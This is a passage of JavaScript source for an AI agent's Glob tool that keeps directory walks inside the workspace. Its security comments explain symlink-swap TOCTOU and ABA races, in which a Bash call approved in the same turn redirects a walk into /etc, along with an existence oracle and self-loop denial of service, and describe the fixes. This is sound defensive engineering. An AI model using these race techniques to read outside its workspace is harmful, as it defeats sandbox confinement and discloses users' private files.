    if (state.stop === null) walkStarted = true
    if (walkStarted && globWalkStartHook) await globWalkStartHook()
    try {
      for (const p of patterns) {
        if (state.stop !== null || files.length >= GLOB_COLLECT_CEILING) return
        const { matchers } = compileCaseCheck(p)
        const directoryOnly = p.endsWith('/')
        await walkGlob({ realRoot, matchers, cwdRealCache: walkCache, cwdCacheTtl: walkCacheTtl, state, results: files, maxEntries, directoryOnly })
      }
    } finally {
      release()
    }
  }
  const collect = collectAll()
  if (trackedGlobWalks) {
    const tracked = trackedGlobWalks
    tracked.add(collect)
    const untrack = () => { tracked.delete(collect) }
    collect.then(untrack, untrack)
  }
  // Attach a catch BEFORE the race: if the walk rejects after the deadline has
  // already settled it, the rejection would otherwise be unhandled.
  let walkError = null
  collect.catch((err) => { walkError = err })
  try {
    await Promise.race([collect, deadlineReached])
  } catch (err) {
    walkError = err
  }
  clearTimeout(deadline)
  signal?.removeEventListener?.('abort', onAbort)
  slot.cancel()
  if (walkError) {
    return { content: `Glob failed: ${walkError?.message || String(walkError)}`, isError: true }
  }
  if (state.stop === 'timed out') {
    if (!walkStarted) {
      warnIfGlobWalksStuck(timeoutMs)
      return {
        content: `Glob timed out after ${timeoutMs}ms (waited ${timeoutMs}ms for a free walk slot; ${globWalkSlots.active} ${globWalkSlots.active === 1 ? 'walk was' : 'walks were'} busy)`,
        isError: true,
      }
    }
    return { content: `Glob timed out after ${timeoutMs}ms`, isError: true }
  }
  if (state.stop === 'interrupted') return { content: 'Glob interrupted', isError: true }
  if (state.stop === 'too many entries') {
    return {
      content: `Glob visited more than ${maxEntries} filesystem entries without finishing — narrow the pattern or use "path"`,
      isError: true,
    }
  }
  // #7357 — a match containing an embedded newline cannot be told apart, in a
  // '\n'-joined text result, from two separate matches: `sub/deep/nl\nSECRET`
  // reads back as `sub/deep/nl` and `SECRET` on two lines, and the second of
  // those is a path that does not exist as spelled. NUL is the only byte a
  // POSIX filename cannot contain, but the tool_result handed back to the
  // model is plain '\n'-joined text (not NUL-delimited), so there is no
  // encoding that stays both unambiguous AND a single text line. Dropping is
  // the one option of the two the issue names ("emitted unambiguously or
  // skipped, never split") that needs no new escape syntax for the model to
  // learn, and it is applied identically here and in the container path
  // (docker-byok-session.js's `_containerGlob`) so the two backends agree on
  // what "the same input" means. This is a display-format decision, not a
  // containment one — the match is not a security-relevant withholding, so it
  // gets no daemon-log line the way an escaping match does.
  let kept = files.filter((f) => !f.includes('\n'))
  // #7918 — two DIFFERENT brace alternatives can match the SAME real path
  // (`{*/dup,nested/*}` — both alternatives match `nested/dup`), and each
  // alternative's `walkGlob` call pushes into the SAME shared `files` array,
  // so a multi-pattern call can push the same relPath twice where a single
  // pattern's own walk never could (one walk visits each real directory at
  // most once, per `visitedDirs`). Scoped to `patterns.length > 1` so the
  // overwhelmingly common single-pattern path pays no Set-construction cost
  // for a case that cannot occur there.
  if (patterns.length > 1) kept = Array.from(new Set(kept))
  // A withheld match is reported as no match, with no count and no marker.
  // Anything that distinguishes "matched, but outside" from "matched nothing"
  // is an existence ORACLE: a workspace that contains `esc -> /` turns one bit
  // per call into filesystem enumeration, on a tool that is auto-approved in
  // `acceptEdits`. The confinement is proven by tests, not by a runtime marker.
  if (kept.length === 0) return { content: `No matches for ${pattern}`, isError: false }

  // Sort. Every shell glob does, and `walkGlob` yields in filesystem
  // traversal order (deterministic-but-different from a shell's, same as the
  // old `fs.glob`-based walk was), which would reshuffle the whole listing for
  // a one-file change and destroy the alphabetical grouping that makes a long
  // result readable.
  kept.sort()

  // TRUNCATION IS ANNOUNCED. The oracle argument that justifies silence for
  // withheld matches does not apply here: a count of in-workspace matches
  // reveals nothing about anything outside it, and silently dropping paths
  // makes Glob wrong by omission with nothing to tell the model.
  if (kept.length > GLOB_MAX_MATCHES) {
    const total = files.length >= GLOB_COLLECT_CEILING ? `${kept.length}+` : `${kept.length}`
    const shown = kept.slice(0, GLOB_MAX_MATCHES)
    shown.push(`[truncated: showing ${GLOB_MAX_MATCHES} of ${total} matches — narrow the pattern or use "path"]`)
    return { content: shown.join('\n'), isError: false }
  }
  return { content: kept.join('\n'), isError: false }
}

/**
 * #7901 — the self-implemented replacement for `fs.glob`'s own walk+match.
 * Walks `realRoot` one real directory at a time via `fs.promises.opendir`,
 * tracking which positions in `matchers` (from `compileCaseCheck`) are still
 * reachable — the same array-wildcard DP `caseCheckPasses` already runs
 * post-hoc over a KNOWN full path, here computed INCREMENTALLY, one real
 * directory level at a time, so it can decide which subdirectories are worth
 * opening at all instead of enumerating everything and filtering afterward.
 *
 * `active`/`next` are boolean arrays of length `matchers.length + 1`; index
 * `k` means "matchers[0..k) have successfully aligned with every real
 * segment consumed so far". `closeGlobstars` propagates a `**` matcher's
 * "matches zero segments" case (so `k` reachable via a `**` at position `k`
 * makes `k+1` reachable too, with no directory read needed) — the same
 * prefix-OR trick `caseCheckPasses` uses for `**`, just applied as the walk
 * descends instead of after the fact.
 *
 * MATCH: whenever `next[matchers.length]` is true for an entry, the pattern
 * is fully satisfied — that entry (file or directory, matching `fs.glob`'s
 * own behavior of returning either) is a result. DESCEND: whenever `next` has
 * any true bit at an index below `matchers.length`, there is a still-
 * incomplete (or still-`**`-absorbing) alignment that a deeper real segment
 * could complete, so a directory (or a symlink that might resolve to one) is
 * opened; an ordinary file never is, at zero extra cost.
 *
 * SECURITY (#7341/#6923, carrying forward into #7901) — a symlinked entry is
 * realpath-validated against `realRoot` via the shared componentwise resolver
 * BEFORE it is either reported as a match or descended into. An entry whose
 * real target resolves outside the workspace is withheld silently (never
 * matched, never opened) — stronger than the predecessor's post-hoc filter,
 * which let `fs.glob` enumerate an out-of-bounds symlinked directory's
 * contents first and discarded the result afterward; this walk never opens
 * it. FAIL-CLOSED: a symlink that cannot be resolved (ELOOP, EACCES, a depth
 * bomb) is withheld the same way.
 *
 * SECURITY (review of #7901, TOCTOU — closed properly in round 2) — an
 * ordinary (non-symlink-AT-LISTING-TIME) directory is NOT trusted on
 * `dirent`'s type alone before being opened: `fs.promises.opendir` batches
 * several dirents per underlying `readdir(2)` call, and this walk is
 * strictly sequential within a directory, so an entry late in a large
 * listing is reached only after every earlier one (including a deep
 * subtree) has been fully processed — the type Node captured for it can be
 * stale by then. Chroxy fans every tool block a model approves in one turn
 * out CONCURRENTLY (`byok-session.js`'s `Promise.all`, #7356), so a Bash
 * call approved in the SAME turn as a Glob call can replace a plain
 * directory with a symlink to anywhere while this walk is still busy
 * elsewhere in the tree. Measured directly (byok-tool-executor.test.js): an
 * unpatched walk over a 60-sibling directory followed exactly such a swap
 * straight into the attacker's target and returned matches from OUTSIDE the
 * workspace, reported under a workspace-looking `relPath`. A first attempt
 * at closing this (round 2's `resolveNonSymlinkDescend`) re-`lstat`ed
 * immediately before returning a path string for `walk` to `opendir` — but
 * that is STILL check-then-use: the two calls are independent, so a swap
 * landing in the gap between them is exactly as invisible as one landing
 * before the check. A round-2 REFINEMENT (`resolveNonSymlinkDescend` folded
 * into an early version of `openVerifiedDirForDescend`) collapsed that into
 * one `opendir` immediately re-verified by a second `lstat` on the same
 * path — narrower, but still an ABA: a swap-to-symlink before the `opendir`
 * and a swap-BACK before the second `lstat` both went undetected, because
 * neither `lstat` ever inspected the object `opendir` had actually opened.
 * `walk`'s call site now routes every directory-shaped descent —
 * symlink-flagged or not — through {@link openVerifiedDirForDescend}, which
 * opens with `O_NOFOLLOW` and verifies identity via `fstat` on the opened
 * handle itself (never a fresh path lookup), then reads entries from that
 * SAME verified object where the platform allows it, and hands `walk` the
 * already-open, already-verified `Dir` directly — no path is ever handed
 * back for a second, disconnected open to (not) re-check. See that
 * function's doc for how the open and the listing are bound together.
 *
 * SECURITY (#7355/#7899) — case-sensitive by construction: every comparison
 * is `segmentMatches(matcher, dirent.name)` against the REAL name `opendir`
 * just read, never a pattern-echoed candidate, so there is no case-folding
 * layer left to disagree with (host and container Glob, and Claude Code's own
 * Glob, now agree on every pattern shape a fuzz found disagreement on,
 * negated bracket classes included — `segmentMatches`/`advanceToken` never
 * had a nocase mode to begin with).
 *
 * DOT HANDLING — a bare wildcard/class token never stands for a real
 * segment's leading dot (`advanceToken`'s dot guard, `parseSegmentTokens`'s
 * doc), matching `fs.glob`'s own observed default exactly (verified directly
 * against Node 22's `glob()`): `.env*` and `.[a-z]*` still find `.envrc`,
 * `*.ts`/`?env`/most bracket classes do not, and `*` never lists a
 * dotfile/dotdir unless a pattern segment explicitly spells a leading
 * literal dot for that level. `**` follows the SAME rule for its own zero-
 * width closure (a bare trailing `**` never lists a dotfile/dotdir either),
 * but #7912 — verified directly against Node's own `internal/fs/glob.js`
 * GLOBSTAR algorithm, not merely observed — its CROSSING behavior (whether
 * it absorbs a dot-named directory on the way to a deeper match) is a
 * narrower exception: a dot-named entry is absorbed exactly when the
 * pattern segment immediately after this run of `**`s explicitly matches
 * that entry's own name (`nextNonGlobstar`, below) — so `**\/.*` crosses
 * `.hidden` to reach `.hidden/.deepdot` (the wildcard `.*` matches
 * `.hidden`'s own name too), while `**\/*` never crosses any dot directory
 * at all (a bare `*` matches no dot name, ever) and `**\/.deepdot` (a
 * DIFFERENTLY-named literal tail) does not cross `.hidden` either, because
 * `.deepdot` does not match `.hidden`'s name — see `walkGlob`'s per-entry
 * globstar handling for the exact mechanism.
 *
 * BOUNDS — the caller's deadline/abort race is checked (`state.stop`) at the
 * top of every directory and before every entry, so an `opendir` read (a
 * real, yielding async op) is never more than one entry away from noticing a
 * stop. On the macOS/win32 path-based fallback (#7919) entries arrive in
 * verification rounds of up to FALLBACK_VERIFY_BATCH, so a stop can wait for
 * the round in progress to finish (at most one round's concurrent lstats plus
 * one parent re-check) before the next per-entry check sees it.
 * `GLOB_COLLECT_CEILING` bounds MATCHES the same way the old walk did;
 * `maxEntries` (`globMaxEntriesVisited()`) additionally bounds total entries
 * VISITED regardless of match count, for the #7356 shape (an enormous tree, almost no
 * matches) where the collect ceiling never engages.
 *
 * `__testDescendSeam` and `__testForcePathFallback` are TEST-ONLY: the seam is
 * awaited at the phases listed on openVerifiedDirForDescend, and the flag
 * routes Linux through the macOS/win32 fallback so its tests bite on Linux CI.
 * The production caller (runGlob) passes neither.
 *
 * @param {{realRoot: string, matchers: Array, cwdRealCache: Map, cwdCacheTtl: number, state: {stop: string|null, visited: number}, results: string[], maxEntries: number, directoryOnly?: boolean, __testDescendSeam?: (target: string, phase: string, names?: string[]) => Promise<void>, __testForcePathFallback?: boolean}} args
 */
async function walkGlob({ realRoot, matchers, cwdRealCache, cwdCacheTtl, state, results, maxEntries, directoryOnly, __testDescendSeam, __testForcePathFallback = false }) {
  const m = matchers.length
  // SECURITY/DoS (#7910 review round 2) — real directories on the CURRENT
  // descent path (root down to here), keyed by `dev:ino`. A plain filesystem
  // tree can never revisit an ancestor directory — that would require an
  // actual cycle — so tracking every descent unconditionally costs nothing
  // there and only ever REFUSES when a symlink's resolved target is already
  // an ancestor of the entry naming it, which is exactly the shape measured
  // directly here: `**/selfloop/**` against `selfloop -> .` (self-referential)
  // grew UNBOUNDED on the round-2 code (200+ matches, no cap but `maxEntries`/
  // the componentwise resolver's own symlink-depth ceiling) because the
  // existing `detHandoff`/`canDescendSymlink` gate answers "was this entry
  // named determinately", not "have we already been here" — a determinate
  // literal segment re-matching the SAME repeating name at every depth of its
  // own self-loop sails through that gate every time. Stack discipline (added
  // in `walk`, removed in its `finally`) means a real DIAMOND — the same real
  // directory reached via two separate, non-overlapping symlinks elsewhere in
  // the tree — is not spuriously refused; only an actual ancestor-revisit is.
  const visitedDirs = new Set()
  // `{ bigint: true }` stats (see `openVerifiedDirForDescend`) — a plain
  // Number would lose precision for a large volume's inode, and this key
  // needs exact equality: a false COLLISION (two different directories
  // hashing the same key) would wrongly refuse a legitimate descent — safe
  // (fail-closed), but not correct — while precision here is free.
  function dirKey(stat) { return `${stat.dev}:${stat.ino}` }
  // #7910 review (parity/DoS) — precomputed ONCE per Glob call: which matcher
  // positions are DETERMINATE segments (no bare `*`/`?` anywhere in the
  // segment — a fully-literal segment, a bracket class, or a brace whose every
  // alternative is itself determinate; `**` is never determinate). Verified
  // directly against Node 22's `glob()`: it follows a symlinked directory, and
  // lets a trailing `**` close with zero width onto a non-directory entry,
  // when the segment that named that entry is determinate (`src-link/*`,
  // `[s]rc-link/*`, `{src-link,x}/*`, `plainfile.txt/**`, `[p]lainfile.txt/**`
  // all do) but refuses when it is not (`?rc-link/*`, `*/*`, `*.txt/**`,
  // `pl?infile.txt/**` do not) — see `walk`'s two call sites below.
  const determinateSegment = matchers.map((tok) => tok !== CASE_CHECK_GLOBSTAR && isDeterminateSegmentTokens(tok))

  // #7912 — precomputed ONCE per Glob call, alongside `determinateSegment`:
  // for each `**` position `k`, the index of the first REAL (non-`**`)
  // matcher after it, skipping over any further consecutive `**`s, or `m`
  // when none remains (a trailing `**`, or a run of `**`s with nothing after
  // it). Drives the dot-crossing rule just below — see its doc.
  const nextNonGlobstar = matchers.map((tok, k) => {
    if (tok !== CASE_CHECK_GLOBSTAR) return -1
    let j = k + 1
    while (j < m && matchers[j] === CASE_CHECK_GLOBSTAR) j++
    return j
  })

  // #7916 — a `**`-free pattern never needs the ancestor refusal: its
  // matchers each consume one real path segment, so depth is bounded by the
  // pattern's length. That needs no flag here: the refusal below only applies
  // while a `**` is active in the child's index set (`hasActiveGlobstar`),
  // which a `**`-free pattern never has. Breadth is bounded by `maxEntries`
  // and the deadline, as for an acyclic symlink lattice (#7918 review).

  function closeGlobstars(active) {
    for (let k = 0; k < m; k++) {
      if (active[k] && matchers[k] === CASE_CHECK_GLOBSTAR) active[k + 1] = true
    }
    return active
  }

  function hasActiveGlobstar(active) {
    for (let k = 0; k < m; k++) if (active[k] && matchers[k] === CASE_CHECK_GLOBSTAR) return true
    return false
  }

  function mergeActive(a, b) {
    return a.map((v, i) => v || b[i])
  }

  function shouldStop() {
    return state.stop !== null || results.length >= GLOB_COLLECT_CEILING
  }

  async function walk(dirAbs, relPrefix, active, preOpened) {
    // `preOpened` (`{dh, key, fh}`) — #7910 review round 2 (TOCTOU) — every
    // recursive call below already went through `openVerifiedDirForDescend`,
    // which opened AND identity-verified this exact directory itself;
    // opening it a SECOND time here, by path, would throw that verification
    // away and reintroduce the very race it exists to close (see that
    // function's doc). Only the top-level call (the walk's `realRoot`) arrives
    // without one and opens the root through the same function. A pre-opened handle must still be
    // closed on the early-stop path below — it is already-open regardless of
    // whether `walk` goes on to use it. `fh` (#7910 review round 3) — present
    // only on the platforms where `dh` was reopened from an already-verified
    // fd (see `openVerifiedDirForDescend`'s "ABA" doc) — must stay open for
    // exactly as long as `dh` is in use, since `dh`'s entries are read
    // through it, and is closed alongside `dh` everywhere `dh` is closed.
    if (shouldStop()) {
      if (preOpened) {
        await preOpened.dh.close().catch(() => {})
        if (preOpened.fh) await preOpened.fh.close().catch(() => {})
      }
      return
    }
    let dh = preOpened?.dh
    let key = preOpened?.key
    let fh = preOpened?.fh
    if (!dh) {
      // The top-level (root) call. `dirAbs` is the canonical path the caller
      // validated. The root is opened like any other directory: no-follow open, identity from the opened
      // descriptor, and (where the platform has /proc/self/fd) listing and
      // child lookups through that descriptor. Its key is registered so a
      // symlink ANYWHERE in the tree that resolves back to it is also caught
      // as a cycle, not just a loop among its descendants (#7910 review
      // round 2).
      const rootOpen = await openVerifiedDirForDescend(
        dirAbs, '', realRoot, cwdRealCache, cwdCacheTtl, true, visitedDirs, dirKey, __testDescendSeam, __testForcePathFallback, null,
      )
      if (!rootOpen) return
      dirAbs = rootOpen.path
      dh = rootOpen.dh
      key = rootOpen.key
      fh = rootOpen.fh
    }
    // Only the call that ADDED the key may remove it. A re-entry into an
    // ancestor (a crossing, or a `**`-free chain) arrives with the key already
    // held by the call further up the path; deleting it on the way out would
    // leave the parent still inside that directory with no guard, and every
    // later sibling link would read `ancestor: false` (measured: 3 self-loops
    // under `**/[abc]/**` went 6ms -> a 30s deadline).
    const ownsKey = !visitedDirs.has(key)
    visitedDirs.add(key)
    try {
      for await (const dirent of dh) {
        if (shouldStop()) return
        state.visited++
        if (state.visited > maxEntries) { state.stop = 'too many entries'; return }

        const name = dirent.name
        const next = new Array(m + 1).fill(false)
        const isSymlink = dirent.isSymbolicLink()
        // #7916 — see `crossSet`'s doc below.
        const crossSet = new Array(m + 1).fill(false)
        let canCross = false
        // `detHandoff[k+1]` — #7910 review — true when `next[k+1]` was set
        // THIS STEP by a determinate, non-globstar segment explicitly
        // matching `name` (as opposed to a `**`'s own absorption, or a
        // non-determinate `*`/`?` match). Drives both call sites below.
        const detHandoff = new Array(m + 1).fill(false)
        // Did the TRAILING globstar (if any) legitimately absorb THIS entry's
        // own name via its dot-guarded absorption test? If so, it consumed
        // the entry itself and needs no determinate source to close on it —
        // see the closure-gate doc below.
        let globstarAbsorbedLast = false
        for (let k = 0; k < m; k++) {
          if (!active[k]) continue
          if (matchers[k] === CASE_CHECK_GLOBSTAR) {
            // #7912 — `**` does not, in general, absorb a hidden entry (see
            // parseSegmentTokens's DOT HANDLING doc; matches fs.glob's own
            // default of never listing a dotfile/dotdir at any depth for a
            // BARE `**`). The one exception, verified directly against Node
            // 22's `glob()` (`internal/fs/glob.js`'s own GLOBSTAR handling —
            // `isDot`/`matchesDot`/`nextNonGlobIndex`): a dot-named entry IS
            // visible to `**` when the pattern segment immediately following
            // this run of `**`s (skipping over any further `**`s —
            // `nextNonGlobstar[k]`, precomputed above) EXPLICITLY matches
            // that entry's own name. This is why `**/.*` finds
            // `.hidden/.deepdot` (`.*` matches both `.hidden`, letting `**`
            // cross it, and then `.deepdot` two levels down) while
            // `**/.deepdot` (a plain literal tail) finds nothing (`.deepdot`
            // the literal does not equal `.hidden`, so `**` never even
            // crosses into it to look) and `**/*` never crosses any dot
            // directory at all (a bare `*` never matches a dot name — see
            // the acceptance note on `walkGlob`'s doc). A trailing `**` (no
            // segment after it, `nextNonGlobstar[k] === m`) always keeps the
            // original, unconditional refusal — there is no "next segment"
            // to grant the exception.
            const dotOk = name[0] !== '.' || (
              nextNonGlobstar[k] < m && segmentMatches(matchers[nextNonGlobstar[k]], name)
            )
            if (dotOk) {
              next[k] = true
              if (k === m - 1) globstarAbsorbedLast = true
              // #7916 — `crossSet`: Node 22's `glob()` (read directly,
              // `internal/fs/glob.js`, the GLOBSTAR arm) lets a `**` followed
              // by more pattern descend a SYMLINKED directory whose own name
              // the very next segment matches, handing the symlink's children
              // that next segment again — and ONLY it: the `**` itself is not
              // carried into the symlink (`**/*` finds `src-link/index.ts`,
              // `**/*/*` finds `src-link/utils/helper.ts`, `**/index.ts` and
              // `*/*` find nothing under it). The index set is therefore
              // `{k+1}` alone, never `next`. That is also what bounds it: a
              // crossing needs a `**` at k, and the child no longer has one
              // at k, so each crossing along a path starts from a strictly
              // later `**` than the last — at most one per `**` in the
              // pattern, which is why a crossing may re-enter an ancestor
              // (`**/*` through `sub/selfloop -> .`, which fs.glob also
              // finds) where the persisting-`**` descent below may not.
              // That bounds DEPTH only. Fan-out (many links, many
              // directories) is bounded by the same limits as before: the
              // deadline and `maxEntries`.
              // Containment is untouched: the descent below is the same
              // `validateRawPathWithinCwd` + `openVerifiedDirForDescend` one.
              if (isSymlink && k + 1 < m && matchers[k + 1] !== CASE_CHECK_GLOBSTAR && segmentMatches(matchers[k + 1], name)) {
                crossSet[k + 1] = true
                canCross = true
              }
            }
          } else if (segmentMatches(matchers[k], name)) {
            next[k + 1] = true
            if (determinateSegment[k]) detHandoff[k + 1] = true
          }
        }
        closeGlobstars(next)

        // #7901 round 2 (Windows parity) — `join()`, not a hardcoded `/`, so
        // the result carries the PLATFORM-native separator (`\` on Windows),
        // matching what the pre-#7901 walk returned via `path.relative()`
        // (also platform-native) rather than silently switching Windows Glob
        // results from `sub\file.ts` to `sub/file.ts`. `join('', name)`
        // collapses to plain `name` (verified: no leading separator), so this
        // needs no separate empty-prefix branch.
        const relPath = join(relPrefix, name)
        let childAbs
        if (isSymlink) {
          let resolved
          try {
            resolved = await validateRawPathWithinCwd(relPath, realRoot, cwdRealCache, cwdCacheTtl)
          } catch {
            resolved = null // FAIL CLOSED — ELOOP, EACCES, etc. withhold, never trust
          }
          if (!resolved || !resolved.valid) continue
          childAbs = resolved.realPath
        } else {
          childAbs = join(dirAbs, name)
        }

        // SECURITY/DoS (#7910 review, item 3 — corrected in round 2) — a
        // TRAILING `**` closing with ZERO width (matching no real segment of
        // its own) onto a NON-directory entry is only valid when the entry
        // that immediately precedes the close was named by a DETERMINATE
        // segment (verified directly: `plainfile.txt/**`/`[p]lainfile.txt/**`
        // match a plain FILE `plainfile.txt`; `pl?infile.txt/**`/`*.txt/**`
        // do not — same rule for a symlink: `[f]ile-link.txt/**` matches a
        // symlink to a FILE exactly like a plain file does, verified
        // directly) — or when the globstar legitimately ABSORBED this
        // entry's own name via its own dot-guarded test
        // (`globstarAbsorbedLast`; that case needs no gate at all, since the
        // entry was genuinely consumed as a real segment, file or directory,
        // same as any ordinary `**` leaf match — `sub/**` finding a plain
        // file `sub/file.ts` is completely ordinary). A PLAIN directory
        // entry never needs the determinate check at all: `**` matching
        // zero of a real directory's contents is always well-formed,
        // determinate or not. A SYMLINK entry is NOT automatically
        // "dir-like" the way round 2's original `isDirLike =
        // dirent.isDirectory() || dirent.isSymbolicLink()` treated it — that
        // unconditionally exempted EVERY symlink from this gate regardless
        // of what named it, letting `*/**`/`?rc-link/**`/`[s]*-link/**` (all
        // NON-determinate — `[s]*-link` contains a bare `*` token, so
        // `isDeterminateSegmentTokens` correctly still calls the whole
        // segment non-determinate) spuriously close zero-width onto a
        // symlinked directory, and `*.txt/**` onto a symlinked FILE, none of
        // which real `fs.glob` does (verified directly: all four give zero
        // matches). Unlike the DESCEND decision below, target type (file vs
        // directory) does NOT gate this closure — `detHandoff[m-1]` alone
        // is the exact line `fs.glob` draws here, same as a plain file.
        if (next[m] && m >= 1 && matchers[m - 1] === CASE_CHECK_GLOBSTAR && !globstarAbsorbedLast) {
          const closesWithZeroWidth = isSymlink ? detHandoff[m - 1] : (dirent.isDirectory() || detHandoff[m - 1])
          if (!closesWithZeroWidth) next[m] = false
        }

        // SECURITY/parity (#7910 review round 2; refined #7917) — a pattern
        // ending in `/` (`directoryOnly`, from `runGlob`) means directories
        // only. For an ORDINARY entry this is `dirent.isDirectory()`,
        // matching `fs.glob` exactly: verified directly, a symlink pointing
        // AT a directory reached only by a NON-determinate segment (`*/`,
        // `?irlink/`) is still excluded — same as a plain file. #7917 — but
        // verified directly, `fs.glob`'s own trailing-slash filter draws a
        // SECOND distinction its own source (`internal/fs/glob.js`'s
        // `Pattern#isLast`/the literal-string result branch) does not apply
        // any directory check to at all: a symlink named by a DETERMINATE
        // segment (`src-link/`, `[d]irlink/`, even `filelink.txt/` — a
        // symlink to a plain FILE) is matched with NO type check whatsoever,
        // not even "does the target resolve to a directory". `detHandoff[m]`
        // (already computed above, per entry, for the zero-width-closure
        // gate) is exactly "was this entry's own name matched THIS step by a
        // determinate, non-globstar segment", so it is reused here rather
        // than re-derived.
        if (next[m] && (!directoryOnly || dirent.isDirectory() || (isSymlink && detHandoff[m]))) results.push(relPath)
        if (shouldStop()) return

        let canContinuePattern = false
        for (let k = 0; k < m; k++) { if (next[k]) { canContinuePattern = true; break } }
        // SECURITY/DoS (#7910 review, item 1) — a SYMLINKED directory is only
        // descended into when SOME active, non-globstar, DETERMINATE segment
        // explicitly matched this entry's name this step (`detHandoff`).
        // Verified directly against Node 22's `glob()`: `src-link/*`,
        // `src-link/**`, `[s]rc-link/*`, `{src-link,x}/*` all follow a
        // symlinked `src-link`; `?rc-link/*`, `*/*` do not. A symlinked
        // directory reached ONLY via `**` absorption (bare `**`, never
        // descends past a symlink — the standard reason `**` needs symlink
        // protection at all, to bound recursion) or ONLY via a
        // non-determinate wildcard is listed as a match above but never
        // opened — this is also what makes a symlink self-loop (`a -> .`)
        // terminate after exactly the literal-segment chain the PATTERN
        // itself spells out, rather than being re-discovered at every `**`
        // depth. A plain (non-symlink) directory is unaffected — recursing
        // into an ordinary directory carries no symlink risk regardless of
        // how it was reached.
        const canDescendSymlink = !isSymlink || detHandoff.slice(0, m).some(Boolean)
        const descendNext = canContinuePattern && canDescendSymlink && (dirent.isDirectory() || isSymlink)
        if (descendNext || canCross) {
          // SECURITY (review of #7901 round 2, TOCTOU) — `childAbs` (for a
          // symlink-flagged entry, `resolved.realPath` from the
          // `validateRawPathWithinCwd` call above; for a plain-directory-
          // flagged one, a plain `join`) is a DECISION, not a proof that
          // survives to the `opendir` about to happen — some real time still
          // elapses between deciding "this is what we'd open" and actually
          // opening it (at minimum, the `await` boundary below; `dirent`'s
          // own type can already be stale before this line even runs, see
          // `openVerifiedDirForDescend`'s doc). Route through it rather than
          // opening `childAbs` directly, so the open and the LAST identity
          // check that vouches for it are inseparable — no path is ever
          // handed back for a caller to re-resolve blind.
          const descend = await openVerifiedDirForDescend(
            childAbs, relPath, realRoot, cwdRealCache, cwdCacheTtl, isSymlink, visitedDirs, dirKey, __testDescendSeam, __testForcePathFallback,
            { path: dirAbs, key, fh, name },
          )
          if (descend) {
            // An ancestor re-entry is only refused while a `**` would persist
            // into it (the round-2 DoS shape); a set with no `**` in it
            // advances the pattern at every hop and is bounded by its length,
            // so it is allowed (`**/selfloop/*`). Otherwise keep only the
            // crossing's own indices, if any.
            const merged = descendNext ? mergeActive(next, crossSet) : crossSet
            const childActive = !descend.ancestor || !hasActiveGlobstar(merged) ? merged : (canCross ? crossSet : null)
            if (childActive) await walk(descend.path, relPath, childActive, { dh: descend.dh, key: descend.key, fh: descend.fh })
            else {
              await descend.dh.close().catch(() => {})
              if (descend.fh) await descend.fh.close().catch(() => {})
            }
          }
        }
      }
    } finally {
      if (ownsKey) visitedDirs.delete(key)
      await dh.close().catch(() => {})
      if (fh) await fh.close().catch(() => {})
    }
  }

  const initial = new Array(m + 1).fill(false)
  initial[0] = true
  closeGlobstars(initial)
  await walk(realRoot, '', initial)
}

/**
 * SECURITY (review of #7901 round 3, the ABA hole in round 2's identity
 * check) — open AND identity-verify a directory for `walk` to descend into,
 * for EITHER a symlink-flagged entry or a plain-directory-flagged one.
 *
 * ── The hole round 2 left open ──────────────────────────────────────────
 *
 * Round 2 (`lstat(target)` → `opendir(target)` → `lstat(target)` again →
 * compare dev/ino of the two `lstat`s) verified the PATH, twice, but never
 * inspected the object `opendir` actually opened. That is an ABA gap, not a
 * check-then-use gap: an attacker who (1) swaps `target` for a symlink to
 * `/etc` between the pre-open `lstat` and `opendir` — so `opendir` follows
 * it and returns a `Dir` for `/etc` — and then (2) swaps the real directory
 * BACK before the post-open `lstat` runs, sails through both comparisons:
 * both `lstat`s see the legitimate directory, dev/ino match, and the
 * already-`/etc`-bound `Dir` is handed to `walk` and iterated, disclosing
 * `/etc`'s entries under a workspace-looking `relPath`. Chroxy's concurrent
 * per-turn tool dispatch (`byok-session.js`'s `Promise.all`, #7356) gives an
 * attacker-controlled Bash call approved in the same turn the real time to
 * land both swaps while a Glob walk is busy elsewhere in the tree.
 *
 * ── The fix: verify the OPENED object, not the path ─────────────────────
 *
 * `openNoFollow` (`ws-file-ops/open-nofollow.js`, #7280 — the one
 * symlink-refusing `open()` for this codebase) opens `target` with
 * `O_DIRECTORY` and, on every platform it can, `O_NOFOLLOW` enforced
 * ATOMICALLY by the kernel: if a symlink sits at `target` at the instant of
 * this call — including the ABA's first swap — the open fails outright,
 * `ELOOP`, before anything is read. There is no window afterward in which
 * "swapping back" can retroactively legitimize an open that never happened.
 * The returned `FileHandle` is then `fstat`ed (`{ bigint: true }`, on the fd
 * itself — not a fresh `lstat` by path) and compared to the PRE-open
 * `lstat`: this is the identity of what was actually opened, not of
 * whatever currently sits at the path, which is exactly what round 2's
 * two-`lstat` comparison was missing. This closes the described attack
 * fully — no "swap back" step is ever reachable, because step 1 alone
 * already fails closed.
 *
 * ── Listing: reusing the verified fd where the platform allows it ───────
 *
 * `fs.promises.opendir` accepts only a path, never an fd (verified
 * directly: passing one throws `ERR_INVALID_ARG_TYPE`), so getting `Dir`
 * entries FROM the already-verified handle — rather than a second, path-based
 * open that reintroduces a (smaller) version of the same race — needs an
 * OS-level trick. On **Linux**, `opendir('/proc/self/fd/' + fh.fd)` reopens
 * through the SAME open file description via the kernel's magic-symlink
 * `/proc` entries — verified directly (Docker `node:22-alpine`): entries
 * read this way match the directory at open time even after the original
 * path is renamed aside and replaced with a symlink to an attacker
 * directory afterward, i.e. it is bound to the fd, not re-resolved by path.
 * `fh` is kept open for as long as `dh` is (see `walk`'s `preOpened.fh`) —
 * closing it early would invalidate the magic-symlink target.
 *
 * **macOS has no equivalent** — verified empirically on this exact host,
 * both via Node (`fs.promises.opendir('/dev/fd/' + fh.fd)`) and via a plain
 * shell (`ls -la /dev/fd/N` on an fd opened by `exec N< dir`): both fail
 * `ENOTDIR`, even though `stat()` of that same `/dev/fd/N` path correctly
 * reports it as a directory. This is a devfs limitation (macOS's `/dev/fd`
 * dup-on-open only supports regular files), not a Node bug, and `fs.Dir`
 * exposes no fd a caller could `fstat`/rebind through any other public API.
 * **Windows has no `/proc`-like construct at all.** On both, listing falls
 * back to a second, path-based `opendir(target)`, immediately followed by
 * round 2's original post-open `lstat`-compare (kept, not removed — same
 * fail-closed-on-any-mismatch shape as before).
 *
 * The `openNoFollow` check refuses a link at `target` on every platform. The
 * fallback's own `opendir(target)` takes no flags, so it is followed
 * immediately by the `lstat`-compare above, and its entries are verified by
 * {@link verifyEntriesUnderParent}.
 *
 * `isKnownSymlink` — true when `dirent` was ALREADY flagged as a symlink at
 * listing time and `candidateAbs` is therefore already the confinement-
 * validated `resolved.realPath` from the `validateRawPathWithinCwd` call in
